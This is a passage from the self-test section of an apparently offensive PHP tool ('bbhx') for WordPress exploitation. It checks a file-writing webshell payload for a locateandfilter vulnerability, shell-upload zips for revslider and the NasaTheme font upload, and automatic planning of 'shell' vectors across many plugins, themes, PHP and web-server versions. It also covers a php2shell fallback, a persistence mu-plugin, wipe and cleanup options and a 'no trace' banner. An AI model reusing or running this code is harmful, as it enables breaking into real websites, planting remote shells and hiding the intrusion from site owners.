    foreach (['.env', '.git/config', 'id_rsa', 'backup.sql', 'run_cwd.php', 'wp-config.php', 'wp-config.php.bbhx-bak'] as $fx) @unlink($wd . DIRECTORY_SEPARATOR . str_replace('/', DIRECTORY_SEPARATOR, $fx));
    @rmdir($wd . '/.git');
    foreach (['wp-content/mu-plugins/bbhx-persist.php'] as $fx) @unlink($wd . DIRECTORY_SEPARATOR . str_replace('/', DIRECTORY_SEPARATOR, $fx));
    @rmdir($wd . '/wp-content/mu-plugins'); @rmdir($wd . '/wp-content');
    foreach (['wp-config.php', 'wp-config.php.bbhx-bak', 'payload_wp.php', 'run.php'] as $fx) @unlink($wd . DIRECTORY_SEPARATOR . $fx);
    @rmdir($wd);
    // 6d) locateandfilter (CVE-2026-116625): payload bebas kutip/backslash, lint, simulasi include cache JSON
    $lafP = laf_payload();
    $lafClean = !has($lafP, "'") && !has($lafP, '"') && !has($lafP, '\\')
        && has($lafP, '<?php while(ob_get_level())ob_end_clean();')
        && has($lafP, 'file_put_contents(ABSPATH.base64_decode($_POST[0]),base64_decode($_POST[1]))')
        && has($lafP, 'exit;?>');
    $lafDir = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_laf';
    @mkdir($lafDir, 0777, true);
    $lafCache = $lafDir . DIRECTORY_SEPARATOR . 'cache-preview.json';
    file_put_contents($lafCache, '{"data":[],"index":{"markers":{"' . $lafP . '-red-white":{"symbol":' . json_encode($lafP) . '}}}}');
    $lafRun = $lafDir . DIRECTORY_SEPARATOR . 'run.php';
    file_put_contents($lafRun, '<?php define("ABSPATH", ' . var_export($lafDir . DIRECTORY_SEPARATOR, true) . ');'
        . '$_POST = [0 => base64_encode("laf_out.txt"), 1 => base64_encode("LAF-WRITE-OK")];'
        . 'include ' . var_export($lafCache, true) . ';');
    $oLaf = []; $rcLaf = 1;
    exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($lafRun) . ' 2>&1', $oLaf, $rcLaf);
    $lafOut = implode("\n", $oLaf);
    $lafWritten = (string) @file_get_contents($lafDir . DIRECTORY_SEPARATOR . 'laf_out.txt');
    $lafLint = $lafDir . DIRECTORY_SEPARATOR . 'payload.php';
    file_put_contents($lafLint, $lafP);
    $oLaf2 = []; $rcLaf2 = 1;
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($lafLint) . ' 2>&1', $oLaf2, $rcLaf2);
    $okLaf = $lafClean && $rcLaf === 0 && has($lafOut, laf_ok_marker()) && $lafWritten === 'LAF-WRITE-OK' && $rcLaf2 === 0;
    $okLaf ? ok('locateandfilter payload OK (tanpa kutip/backslash, lint bersih, include cache JSON -> tulis file + penanda LA:OK)')
        : bad('locateandfilter payload: ' . json_encode(['clean' => $lafClean, 'out' => $lafOut, 'written' => $lafWritten, 'lint' => implode(' | ', $oLaf2)]));
    $okLafRel = laf_uploads_rel(new Http('http://x.test'), 'http://x.test/wp-content/uploads/') === 'wp-content/uploads/'
        && laf_uploads_rel(new Http('http://x.test/blog'), 'http://x.test/blog/wp-content/uploads/') === 'wp-content/uploads/'
        && laf_uploads_rel(new Http('http://x.test'), '') === 'wp-content/uploads/';
    $okLafRel ? ok('laf_uploads_rel OK (root, subdir /blog, fallback)') : bad('laf_uploads_rel salah');
    foreach (['cache-preview.json', 'run.php', 'payload.php', 'laf_out.txt'] as $fx) @unlink($lafDir . DIRECTORY_SEPARATOR . $fx);
    @rmdir($lafDir);
    // 6e) ics-calendar (<= 12.3.2): versi, extract data-args hex, field js_args[args][...], marker
    $icsHtml = '<div class="r34ics-ajax-container loading" data-args="4829ba1ad6059088cf90be2bfa5089bd60fa71de">&nbsp;</div>'
        . '<div data-args="zzzz" class="r34ics-ajax-container"></div>'
        . '<p data-args="lain"></p>';
    $icsKeys = ics_extract_keys($icsHtml);
    $icsFields = ics_ajax_fields('4829ba1ad6059088cf90be2bfa5089bd60fa71de', ['title' => 'M', 'view' => 'month', 'url' => 'http://x/f.ics']);
    $okIcs = ics_ver_vuln('12.3.2') === true && ics_ver_vuln('12.4.0') === false && ics_ver_vuln('12.4.1') === false
        && ics_ver_vuln(null) === null && ics_ver_vuln('') === null
        && count($icsKeys) === 1 && $icsKeys[0] === '4829ba1ad6059088cf90be2bfa5089bd60fa71de'
        && ics_valid_key('4829ba1ad6059088cf90be2bfa5089bd60fa71de') && !ics_valid_key('args') && !ics_valid_key('abc')
        && ($icsFields['action'] ?? '') === 'r34ics_ajax' && ($icsFields['subaction'] ?? '') === 'display_calendar'
        && ($icsFields['js_args[args][title]'] ?? '') === 'M' && ($icsFields['js_args[args][url]'] ?? '') === 'http://x/f.ics'
        && has(ics_marker(), 'BBHX-ICS-');
    $okIcs ? ok('ics-calendar builder OK (versi <= 12.3.2 rentan / 12.4.0 aman, extract data-args hex, field js_args[args][...], marker)')
        : bad('ics-calendar builder: ' . json_encode([$icsKeys, $icsFields, ics_ver_vuln('12.3.2'), ics_ver_vuln('12.4.0')]));
    // 6f) auto: plan vektor dari vuln_db, filter --only/--skip, deteksi vektor shell
    $autoRecon = ['plugins' => [
        'locateandfilter' => ['version' => '1.7'],
        'ics-calendar'    => ['version' => '12.3.2'],
        'wp-file-manager' => ['version' => '6.0'],
    ], 'wp' => ['version' => '7.2']];
    $autoHits = vuln_hits($autoRecon['plugins'], '7.2');
    $planAll  = auto_plan($autoRecon, $autoHits, ['only' => null, 'skip' => null]);
    $planOnly = auto_plan($autoRecon, $autoHits, ['only' => 'locateandfilter', 'skip' => null]);
    $planIcs  = auto_plan($autoRecon, $autoHits, ['only' => 'ics-calendar', 'skip' => null]);
    $planSkip = auto_plan($autoRecon, $autoHits, ['only' => null, 'skip' => 'ics-calendar,wp-file-manager']);
    $en = function (array $plan) { $o = []; foreach ($plan as $p) if ($p['enabled']) $o[] = $p['slug']; return $o; };
    $slugAll = array_map(function ($p) { return $p['slug']; }, $planAll);
    $okAuto = in_array('locateandfilter', $slugAll, true) && in_array('ics-calendar', $slugAll, true) && in_array('wp-file-manager', $slugAll, true)
        && $en($planOnly) === ['locateandfilter'] && $en($planIcs) === ['ics-calendar']
        && $en($planSkip) === ['locateandfilter']
        && auto_list_opt('a, b ,c,A') === ['a', 'b', 'c']
        && auto_slug_allowed('wp2shell', ['only' => 'core', 'skip' => null]) && !auto_slug_allowed('wp2shell', ['only' => 'locateandfilter', 'skip' => null])
        && auto_slug_allowed('locateandfilter', ['only' => null, 'skip' => 'ics-calendar'])
        && auto_has_shell_vector($planOnly, ['users' => [], 'pass' => []]) === true
        && auto_has_shell_vector($planIcs, ['users' => [], 'pass' => []]) === false
        && auto_has_shell_vector($planIcs, ['users' => ['admin'], 'pass' => ['x']]) === true
        && auto_vector_map()['ics-calendar']['kind'] === 'info' && auto_vector_map()['locateandfilter']['kind'] === 'shell';
    $okAuto ? ok('auto plan OK (vektor vuln_db, filter --only/--skip, alias core/wp2shell, info-only vs shell vector)')
        : bad('auto plan: ' . json_encode([$slugAll, $en($planOnly), $en($planIcs), $en($planSkip)]));
    // 6f2) tema NasaTheme (Flozen/Zella): vuln_db themes + plan auto + payload zip/URL
    $thHits = array_column(vuln_hits([], null, [
        'flozen-theme' => ['version' => '1.3.4'],
        'zella-theme'  => ['version' => '2.0.7'],
    ]), 'slug');
    $thSafe = vuln_hits([], null, [
        'flozen-theme' => ['version' => '1.5.1'],
        'zella-theme'  => ['version' => '2.6.3'],
    ]);
    $thUnknown = vuln_hits([], null, ['flozen-theme' => ['version' => null]]);
    $dbThemeSlugs = array_column(vuln_db()['themes'] ?? [], 'slug');
    $thSync = !array_diff($dbThemeSlugs, probe_theme_slugs()) && count($dbThemeSlugs) === 2;
    $okThHits = $thSync && in_array('flozen-theme', $thHits, true) && in_array('zella-theme', $thHits, true) && empty($thSafe)
        && count($thUnknown) === 1 && !empty($thUnknown[0]['unknown_version'])
        && nasa_font_ver_vuln('flozen-theme', '1.5.0') === true && nasa_font_ver_vuln('flozen-theme', '1.5.1') === false
        && nasa_font_ver_vuln('zella-theme', '2.6.2') === true && nasa_font_ver_vuln('zella-theme', '2.6.3') === false
        && nasa_font_ver_vuln('zella-theme', null) === null;
    $okThHits ? ok('vuln tema: flozen-theme 1.3.4 + zella-theme 2.0.7 kena, 1.5.1/2.6.3 patched, versi null -> unknown_version, probe sync')
        : bad('vuln tema: ' . json_encode([$thHits, $thSafe, count($thUnknown), $thSync]));
    $thRecon = ['plugins' => [], 'themes' => [
        'flozen-theme' => ['version' => '1.3.4', 'active' => true],
        'zella-theme'  => ['version' => '2.6.3', 'active' => false],
    ], 'wp' => ['version' => '7.2']];
    $thHits2 = vuln_hits([], '7.2', $thRecon['themes']);
    $thPlan = auto_plan($thRecon, $thHits2, ['only' => null, 'skip' => null]);
    $thPlanSkip = auto_plan($thRecon, $thHits2, ['only' => null, 'skip' => 'flozen-theme']);
    $thSlugs = array_map(function ($p) { return $p['slug']; }, $thPlan);
    $thEn = [];
    foreach ($thPlanSkip as $p) if (!empty($p['enabled'])) $thEn[] = $p['slug'];
    $thVec = auto_vector_map();
    $okThPlan = $thSlugs === ['flozen-theme'] && ($thPlan[0]['version'] ?? '') === '1.3.4' && ($thPlan[0]['kind'] ?? '') === 'shell'
        && $thPlan[0]['cve'] === 'CVE-2025-49071'
        && $thEn === [] && isset($thVec['flozen-theme'], $thVec['zella-theme'])
        && auto_slug_allowed('flozen-theme', ['only' => 'flozen-theme', 'skip' => null])
        && !auto_slug_allowed('flozen-theme', ['only' => 'zella-theme', 'skip' => null])
        && auto_has_shell_vector($thPlan, ['users' => [], 'pass' => []]) === true;
    $okThPlan ? ok('auto tema OK (plan flozen-theme 1.3.4 shell CVE-2025-49071, zella 2.6.3 patched gak masuk, --only/--skip, versi batas)')
        : bad('auto tema: ' . json_encode([$thSlugs, $thEn, $thPlan]));
    $thZip = nasa_font_zip('bbhx.php', 'bbhxtest1234');
    $okThZip = is_file($thZip['zip']) && $thZip['dir'] === 'bbhxtest1234' && $thZip['archive'] === 'bbhxtest1234.zip'
        && $thZip['entry'] === 'bbhx.php' && nasa_font_shell_name('x') === 'x.php'
        && nasa_font_shell_name('../a b.php') === 'ab.php'
        && nasa_font_shell_url(new Http('http://x'), 'bbhxabc12345', 'bbhx.php') === 'http://x/wp-content/uploads/nasa-custom-fonts/bbhxabc12345/bbhx.php';
    if ($okThZip && class_exists('ZipArchive')) {
        $z = new ZipArchive();
        $okThZip = ($z->open($thZip['zip']) === true);
        $zbody = $okThZip ? $z->getFromName('bbhx.php') : false;
        if ($okThZip) $z->close();
        if ($zbody !== false) {
            $fz = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_nasa.php';
            file_put_contents($fz, $zbody);
            $oz = []; $rcz = 1;
            exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($fz) . ' 2>&1', $oz, $rcz);
            $okThZip = ($rcz === 0 && has($zbody, 'BBHX_KEY'));
            @unlink($fz);
        } else { $okThZip = false; }
    } else { $okThZip = false; }
    $okThZip ? ok('nasa-font tema: zip payload (1 entry shell v4, lint bersih) + nama entry/URL uploads/nasa-custom-fonts/<dir>/<shell> OK')
        : bad('nasa-font zip/url: ' . json_encode($thZip));
    @unlink($thZip['zip']);
    // 6f2b) auto full + fallback cross-lane (unit, tanpa jaringan)
    $pa = parse_args(['bbhx.php', '-u', 'http://x', 'auto', '--auto-full', '--auto-cleanup', '--auto-wipe', '--no-fallback', '--shell-url', 'http://x/s.php']);
    $okAutoFull = $pa['action'] === 'auto' && $pa['auto_full'] === true && $pa['auto_cleanup'] === true && $pa['auto_wipe'] === true
        && $pa['no_fallback'] === true && $pa['shell_url'] === 'http://x/s.php'
        && auto_shell_rank(['shell_version' => 4, 'exec_engine' => 'ffi']) > auto_shell_rank(['shell_version' => 4, 'exec_engine' => ''])
        && auto_shell_rank(['shell_version' => 4]) > auto_shell_rank(['shell_version' => 3])
        && auto_shell_rank(['shell_version' => 3]) > auto_shell_rank(null)
        && auto_res_ok(['shell' => ['url' => 'http://x/s.php']]) === true
        && auto_res_ok(['ics' => ['status' => 'ok']]) === true
        && auto_res_ok(['ics' => ['status' => 'fail']]) === false
        && auto_res_ok(['dry_run' => true]) === true;
    $fhx = new Http('http://127.0.0.1:9', 1);
    $stX = [];
    $okFbGuard = p2s_fallback_wp($fhx, ['no_fallback' => true], ['is_wp' => true], 'x') === false
        && p2s_fallback_wp($fhx, [], ['is_wp' => false], 'x') === false
        && auto_fallback_p2s($fhx, ['no_fallback' => true], ['stack' => ['server' => ['product' => 'apache'], 'php_version' => '8.4.26']], $stX) === null
        && auto_fallback_p2s($fhx, [], ['stack' => ['server' => ['product' => 'nginx'], 'php_version' => '8.4.26']], $stX) === null
        && auto_fallback_p2s($fhx, [], ['stack' => ['server' => ['product' => 'apache'], 'php_version' => '8.3.40']], $stX) === null
        && $stX === [];
    ($okAutoFull && $okFbGuard) ? ok('auto full/fallback unit OK (flag --auto-full/cleanup/wipe/no-fallback/--shell-url, rank kandidat v4>v3>v1, guard fallback tanpa request)')
        : bad('auto full/fallback unit: ' . json_encode([$okAutoFull, $okFbGuard, $stX]));
    // 6f2c) JSON ok: auto full/fallback + php2shell -> wp auto fallback
    $Gc2 = $G['json_ctx'] ?? null;
    $G['json_ctx'] = ['fail' => false];
    $jOk1 = bbhx_json_is_ok('auto', ['auto' => ['ok' => true, 'shell' => null, 'dry_run' => false]]);
    $jOk2 = bbhx_json_is_ok('auto', ['auto' => ['ok' => false, 'shell' => null, 'ics_inject' => null, 'fallback' => ['from' => 'wp', 'to' => 'php2shell', 'ok' => true]]]);
    $jOk3 = bbhx_json_is_ok('auto', ['auto' => ['ok' => false, 'shell' => null, 'ics_inject' => null, 'fallback' => ['ok' => false]]]);
    $jOk4 = bbhx_json_is_ok('php2shell', ['php2shell' => ['ok' => false, 'stage' => 'profile'], 'auto' => ['ok' => true]]);
    $jOk5 = bbhx_json_is_ok('php2shell', ['php2shell' => ['ok' => false, 'stage' => 'profile']]);
    $jOk6 = bbhx_json_is_ok('auto', ['auto' => ['dry_run' => true]]);
    $G['json_ctx'] = $Gc2;
    ($jOk1 && $jOk2 && !$jOk3 && $jOk4 && !$jOk5 && $jOk6) ? ok('JSON ok fallback OK (auto full ok, auto gagal + fallback php2shell ok, php2shell gagal + auto ok, tanpa fallback tetap false)')
        : bad('JSON ok fallback: ' . json_encode([$jOk1, $jOk2, $jOk3, $jOk4, $jOk5, $jOk6]));
    // 6f3) HFE + 8 plugin advisory 2026-12: vuln_db, versi, probe helper
    $hfeHits = array_column(vuln_hits(['header-footer-elementor' => ['version' => '2.9.6']], null), 'slug');
    $hfeSafe = vuln_hits(['header-footer-elementor' => ['version' => '2.9.10']], null);
    $advHits = array_column(vuln_hits([
        'elementor' => ['version' => '4.4.4'],
        'hostinger-reach' => ['version' => '1.8.4'],
        'litespeed-cache' => ['version' => '7.9.4'],
        'modern-cart' => ['version' => '1.1.3'],
        'woocommerce' => ['version' => '10.7.1'],
        'woocommerce-payments' => ['version' => '10.7.1'],
        'wp-live-chat-support' => ['version' => '10.0.17'],
    ], null), 'slug');
    $advSafe = array_column(vuln_hits([
        'elementor' => ['version' => '4.4.5'],
        'hostinger-reach' => ['version' => '1.8.10'],
        'litespeed-cache' => ['version' => '7.9.6'],
        'modern-cart' => ['version' => '1.1.4'],
        'woocommerce' => ['version' => '11.4.2'],
        'woocommerce-payments' => ['version' => '10.7.3'],
        'wp-live-chat-support' => ['version' => '10.0.18'],
    ], null), 'slug');
    $okAdvHfe = in_array('header-footer-elementor', $hfeHits, true) && empty($hfeSafe)
        && count($advHits) === 7 && empty($advSafe)
        && hfe_ver_vuln('2.9.6') === true && hfe_ver_vuln('2.9.9') === true && hfe_ver_vuln('2.9.10') === false
        && hfe_ver_vuln('1.4.9') === false && hfe_ver_vuln(null) === null && hfe_ver_vuln('') === null;
    $okAdvHfe ? ok('vuln plugin 2026-12: HFE 2.9.6 kena / 2.9.10 aman + 7 advisory lain (elementor 4.4.4, hostinger-reach 1.8.4, litespeed 7.9.4, modern-cart 1.1.3, woocommerce 10.7.1, woocommerce-payments 10.7.1, wp-live-chat-support 10.0.17) kena, versi patched aman')
        : bad('vuln plugin 2026-12: ' . json_encode([$hfeHits, $hfeSafe, $advHits, $advSafe]));
    $hfeHtml = '<header class="ehf-header"><form class="hfe-search-button-wrapper"><input class="hfe-search-form__input" type="search" name="s" value="[hfe_current_year]"></form><nav class="hfe-breadcrumbs"><span class="hfe-breadcrumbs-text">Search results for:[hfe_current_year]</span></nav></header>';
    $hfeMk = hfe_markers($hfeHtml);
    $hfeRaw = hfe_reflect_check($hfeHtml, '2026');
    $hfeExec = hfe_reflect_check('<input class="hfe-search-form__input" value="2026"><span class="hfe-breadcrumbs-text">Search results for:2026</span>', '2026');
    $hfeClean = hfe_reflect_check('<input class="hfe-search-form__input" value="&#x5B;hfe_current_year&#x5D;"><span class="hfe-breadcrumbs-text">Search results for:&#x5B;hfe_current_year&#x5D;</span>', '2026');
    $hfeNoMk = hfe_markers('<html><body>hello</body></html>');
    $okHfeProbe = $hfeMk['search'] && $hfeMk['breadcrumbs'] && $hfeMk['header']
        && $hfeRaw['raw'] && !$hfeRaw['executed'] && has($hfeRaw['evidence'], 'hfe_current_year')
        && $hfeExec['executed'] && !$hfeExec['raw'] && !$hfeClean['raw'] && !$hfeClean['executed']
        && !$hfeNoMk['search'] && !$hfeNoMk['breadcrumbs'] && !$hfeNoMk['header'];
    $okHfeProbe ? ok('hfe probe helper OK (marker search/breadcrumbs/header, raw_reflect vs executed vs neutralized &#x5B;..&#x5D;, evidence)')
        : bad('hfe probe helper: ' . json_encode([$hfeMk, $hfeRaw, $hfeExec, $hfeClean]));
    // 6f4) stack (core/PHP/web server): parser fingerprint + DB cabang + hits
    $spA = stack_parse_server('Apache/2.4.71 (Ubuntu) OpenSSL/3.0.13 PHP/8.3.6', ['server' => 'Apache/2.4.71 (Ubuntu) OpenSSL/3.0.13 PHP/8.3.6']);
    $spN = stack_parse_server('nginx/1.31.8');
    $spL = stack_parse_server('LiteSpeed', ['x-litespeed-cache' => 'hit', 'x-powered-by' => 'PHP/8.3.6']);
    $spP = stack_parse_server('PHP 8.3.6 Development Server');
    $spC = stack_parse_server('cloudflare', ['cf-ray' => 'abc-SIN']);
    $spGuess = stack_wp_version_guess('<link href="/wp-includes/css/dist/block-library/style.min.css?ver=7.2"><link href="/wp-includes/css/dist/x.css?ver=7.2"><script src="/wp-includes/js/jquery/jquery.min.js?ver=3.7.1">');
    $spInfo1 = stack_parse_phpinfo('<h1 class="p">PHP Version 8.3.6</h1>');
    $spInfo2 = stack_parse_phpinfo('<tr><td class="e">PHP Version </td><td class="v">8.3.6 </td></tr>');
    $okStackParse = $spA['product'] === 'apache' && $spA['version'] === '2.4.71' && $spA['php'] === '8.3.6' && $spA['php_src'] === 'server header'
        && $spN['product'] === 'nginx' && $spN['version'] === '1.31.8' && $spN['php'] === null
        && $spL['product'] === 'litespeed' && $spL['version'] === null && $spL['php'] === '8.3.6' && $spL['php_src'] === 'x-powered-by' && $spL['litespeed_hint']
        && $spP['product'] === 'php-builtin' && $spP['version'] === '8.3.6' && $spP['php'] === '8.3.6'
        && $spC['product'] === null && $spC['cdn'] === 'cloudflare'
        && $spGuess === '7.2' && $spInfo1 === '8.3.6' && $spInfo2 === '8.3.6';
    $okStackParse ? ok('stack parse OK (Apache/nginx/LiteSpeed/PHP built-in/cloudflare, PHP header, WP ?ver= fallback, phpinfo)')
        : bad('stack parse: ' . json_encode([$spA, $spN, $spL, $spP, $spC, $spGuess, $spInfo1, $spInfo2]));
    $stHits = function ($wv, $pv, $prod, $sv) {
        return stack_hits([
            'is_wp' => true, 'wp_version' => $wv, 'php_version' => $pv,
            'server' => ['product' => $prod, 'version' => $sv, 'raw' => '', 'cdn' => null, 'via' => null],
        ]);
    };
    $stIds = function ($wv, $pv, $prod, $sv) use ($stHits) { return array_column($stHits($wv, $pv, $prod, $sv), 'id'); };
    $stEq = function ($a, $b) { sort($a); sort($b); return $a === $b; };
    $st0 = $stIds('7.1.1', '8.3.37', 'apache', '2.4.70');
    $st1 = $stIds('7.1.4', '8.3.37', 'apache', '2.4.70');
    $st2 = $stIds('7.2', '8.3.38', 'apache', '2.4.72');
    $stP1 = $stIds('7.2', '8.3.36', 'apache', '2.4.72');
    $stP2 = $stIds('7.2', '8.6.0', 'apache', '2.4.72');
    $stP3 = $stIds('7.2', '8.6.1', 'apache', '2.4.72');
    $stEol = $stHits('7.2', '8.1.2', 'apache', '2.4.72');
    $stEolFlag = true;
    foreach ($stEol as $h) if (in_array($h['id'], ['CVE-2026-109618', 'CVE-2026-151113'], true) && empty($h['eol'])) $stEolFlag = false;
    $stPhpUnk = $stIds('7.2', null, 'apache', '2.4.72');
    $okStackCorePhp = $stEq($st0, ['CVE-2026-87902','CVE-2026-119977','wp-core-baseline-7.1.5','CVE-2026-151113','CVE-2026-137827','CVE-2026-119618','apache-batch-2026-12'])
        && $stEq($st1, ['wp-core-baseline-7.1.5','CVE-2026-151113','CVE-2026-137827','CVE-2026-119618','apache-batch-2026-12'])
        && $st2 === []
        && $stEq($stP1, ['CVE-2026-151113']) && $stEq($stP2, ['CVE-2026-151113']) && $stP3 === []
        && $stEq(array_column($stEol, 'id'), ['CVE-2026-109618','CVE-2026-151113']) && $stEolFlag
        && $stPhpUnk === ['php-unknown'];
    $okStackCorePhp ? ok('stack core+PHP DB OK (WP per-cabang 7.1.1 kena 87902/119977/baseline, 7.1.4 baseline doang, 7.2 aman; PHP php2shell 8.3.36 aman, batch Des 8.3.37/8.6.0 kena, 8.3.38/8.6.1 aman, EOL 8.1 flag)')
        : bad('stack core+PHP DB: ' . json_encode([$st0, $st1, $st2, $stP1, $stP2, $stP3, array_column($stEol, 'id'), $stEolFlag, $stPhpUnk]));
    $sv0 = $stIds('7.2', '8.3.38', 'nginx', '1.31.8');
    $sv1 = $stIds('7.2', '8.3.38', 'nginx', '1.31.9');
    $sv2 = $stIds('7.2', '8.3.38', 'nginx', '1.30.6');
    $sv3 = $stIds('7.2', '8.3.38', 'nginx', '1.30.7');
    $sv4 = $stHits('7.2', '8.3.38', 'litespeed', null);
    $sv5 = $stIds('7.2', '8.3.38', 'litespeed', '6.3.6');
    $sv6 = $stHits('7.2', '8.3.38', 'litespeed', '6.3.7');
    $sv7 = $stIds('7.2', '8.3.38', 'litespeed', '6.3.8');
    $sv8 = $stIds('7.2', '8.3.38', null, null);
    $sv6Unk = true; foreach ($sv6 as $h) if (empty($h['unknown_version'])) $sv6Unk = false;
    $svNginx = ['CVE-2026-121810','CVE-2026-123007','CVE-2026-123633','CVE-2026-123634','nginx-batch-2026-11'];
    $okStackServer = $stEq($sv0, $svNginx) && $sv1 === [] && $stEq($sv2, $svNginx) && $sv3 === []
        && count($sv4) === 1 && $sv4[0]['id'] === 'litespeed-unknown' && !empty($sv4[0]['unknown_version'])
        && has($sv4[0]['cve'], 'CVE-2026-93903') && has($sv4[0]['title'], 'LSQUIC')
        && $stEq($sv5, ['CVE-2026-93903','lsquic-http3-2026-11'])
        && $stEq(array_column($sv6, 'id'), ['CVE-2026-93903','lsquic-http3-2026-11']) && $sv6Unk
        && $sv7 === [] && $sv8 === ['server-unknown'];
    $okStackServer ? ok('stack server DB OK (nginx 1.31.8/1.30.6 kena 5 advisory, 1.31.9/1.30.7 aman; Apache 2.4.70 kena 119618+137827, 2.4.72 aman; LiteSpeed versi hidden/6.3.6/6.3.7 unknown BUILD/6.3.8 aman)')
        : bad('stack server DB: ' . json_encode([$sv0, $sv1, $sv2, $sv3, $sv4, $sv5, array_column($sv6, 'id'), $sv6Unk, $sv7, $sv8]));
    // 6g) tema output (blood & neon): banner, col on/off, box/head
    $Gc = $G['color']; $Gj = $G['json'];
    $G['color'] = true; $G['json'] = false;
    $banner = bbhx_banner(true);
    $hasAnsi = has($banner, "\033[") && has($banner, 'W O R D P R E S S') && has($banner, 'v' . BBHX_VERSION) && has($banner, '█');
    $colOn = col('x', 'r') === "\033[1;38;5;196mx\033[0m" && col('y', 'R') === "\033[1;38;5;160my\033[0m";
    $boxOut = bbhx_box_text('ACCESS GRANTED', ['shell' => 'http://x/bbhx.php'], 'g');
    $headOut = head_text('RECON');
    $boxOk = has($boxOut, "\033[") && has($boxOut, 'ACCESS GRANTED') && has($boxOut, 'http://x/bbhx.php') && has($boxOut, '╔')
        && has($headOut, "\033[") && has($headOut, 'RECON') && has($headOut, '▓▒░');
    $G['color'] = false;
    $boxPlain = bbhx_box_text('ACCESS DENIED', ['tip' => 'x'], 'r');
    $bannerPlain = bbhx_banner(true);
    $plainOk = !has($boxPlain, "\033[") && has($boxPlain, 'ACCESS DENIED') && !has($bannerPlain, "\033[") && has($bannerPlain, 'no trace');
    $G['color'] = $Gc; $G['json'] = $Gj;
    $okTheme = $hasAnsi && $colOn && $boxOk && $plainOk;
    $okTheme ? ok('tema output OK (banner skull+logo, col 256 on/off, box ACCESS GRANTED/DENIED, head ▓▒░)')
        : bad('tema output: ' . json_encode([$hasAnsi, $colOn, $boxOk, $plainOk]));
    // 7) revslider zip: cuma 1 entry revslider/<shell>
    $rz = revslider_zip_file('bbhx.php');
    $okRz = $rz && is_file($rz);
    if ($okRz) {
        $z = new ZipArchive();
        $okRz = ($z->open($rz) === true);
        $names = [];
        if ($okRz) { for ($i = 0; $i < $z->numFiles; $i++) $names[] = $z->getNameIndex($i); $z->close(); }
        $okRz = (count($names) === 1 && $names[0] === 'revslider/bbhx.php');
        if (!$okRz) bad('revslider_zip_file isi: ' . implode(', ', $names));
    }
    $okRz ? ok('revslider_zip_file OK (' . filesize($rz) . ' bytes)') : bad('revslider_zip_file');
    // 8) vuln_db <-> probe slug + matching versi
    $dbSlugs = array_column(vuln_db()['plugins'], 'slug');
    $missing = array_diff($dbSlugs, probe_plugin_slugs());
    $hits = vuln_hits([
        'wp-file-manager'  => ['version' => '6.8'],
        'simple-file-list' => ['version' => '4.2.2'],
        'revslider'        => ['version' => '3.0.95'],
        'wp-symposium'     => ['version' => '14.11'],
        'pro-elements'     => ['version' => '4.2.1'],
        'elementor-pro'    => ['version' => '4.2.1'],
        'forminator'       => ['version' => '1.56.1'],
        'ninja-forms-uploads' => ['version' => '3.3.26'],
        'acf-extended'     => ['version' => '0.9.1.1'],
        'the-events-calendar' => ['version' => '6.17.3'],
        'activitypub'      => ['version' => '9.4.3'],
        'gravityforms'     => ['version' => '3.2.1'],
        'wp-rocket'        => ['version' => '3.24.1'],
        'locateandfilter'  => ['version' => '1.7'],
        'ics-calendar'     => ['version' => '12.3.2'],
        'elementor'        => ['version' => '4.4.4'],
        'header-footer-elementor' => ['version' => '2.9.6'],
        'hostinger-reach'  => ['version' => '1.8.4'],
        'litespeed-cache'  => ['version' => '7.9.4'],
        'modern-cart'      => ['version' => '1.1.3'],
        'woocommerce'      => ['version' => '10.7.1'],
        'woocommerce-payments' => ['version' => '10.7.1'],
        'wp-live-chat-support' => ['version' => '10.0.17'],
    ], null);
    $notHit = array_diff($dbSlugs, array_column($hits, 'slug'));
    ($missing || $notHit) ? bad('vuln_db/probe: missing=' . implode(',', $missing) . ' nothit=' . implode(',', $notHit))
        : ok('vuln_db + probe slug sinkron (' . count($dbSlugs) . ' plugin)');
    // 9) pro-elements/elementor-pro: 4.2.1 kena, patched tidak kena
    $peSlugs = array_column(vuln_hits(['pro-elements' => ['version' => '4.2.1'], 'elementor-pro' => ['version' => '4.2.1']], null), 'slug');
    $peSafe = vuln_hits(['pro-elements' => ['version' => '4.2.2'], 'elementor-pro' => ['version' => '4.4.2']], null);
    (in_array('pro-elements', $peSlugs) && in_array('elementor-pro', $peSlugs) && empty($peSafe))
        ? ok('vuln: pro-elements/elementor-pro 4.2.1 kena, 4.2.2/4.4.2 tidak (patched)')
        : bad('vuln: pro-elements/elementor-pro matching versi salah');
    // 9b) forminator: 1.56.1 kena, 1.56.2 patched
    $fmHits = array_column(vuln_hits(['forminator' => ['version' => '1.56.1']], null), 'slug');
    $fmSafe = vuln_hits(['forminator' => ['version' => '1.56.2']], null);
    (in_array('forminator', $fmHits) && empty($fmSafe))
        ? ok('vuln: forminator 1.56.1 kena, 1.56.2 tidak (patched)')
        : bad('vuln: forminator matching versi salah');
    // 10) bbhx_attr / bbhx_has_attr / pe_parse_forms
    $fixture = '<form class="elementor-form" method="post">'
        . '<input type="hidden" name="post_id" value="12"/>'
        . '<input type="hidden" name="form_id" value="ee55ff66"/>'
        . '<input type="hidden" name="queried_id" value="12"/>'
        . '<input type="email" name="form_fields[email]" required="required" value="">'
        . '<input type="text" name="form_fields[name]" required="required" value="">'
        . '<input type="text" name="form_fields[hp]" style="display:none !important;" value="">'
        . '<input type="file" name="form_fields[file][]" id="form-field-file" class="elementor-field elementor-upload-field" multiple="multiple">'
        . '</form>'
        . '<form class="elementor-form" method="post">'
        . '<input type="hidden" name="post_id" value="13"/>'
        . '<input type="hidden" name="form_id" value="abc123"/>'
        . '<input type="file" name="form_fields[doc]" required="required">'
        . '</form>';
    $parsed = pe_parse_forms($fixture, 'http://x/?p=12');
    $okA = count($parsed) === 2
        && ($parsed[0]['field'] ?? '') === 'file' && empty($parsed[0]['upload_required'])
        && ($parsed[0]['post_id'] ?? '') === '12' && ($parsed[0]['form_id'] ?? '') === 'ee55ff66'
        && ($parsed[0]['post']['action'] ?? '') === 'elementor_pro_forms_send_form'
        && ($parsed[0]['post']['queried_id'] ?? '') === '12'
        && ($parsed[0]['post']['form_fields[email]'] ?? '') === 'bbhx@example.com'
        && ($parsed[0]['post']['form_fields[name]'] ?? '') === 'bbhx'
        && !isset($parsed[0]['post']['form_fields[hp]'])
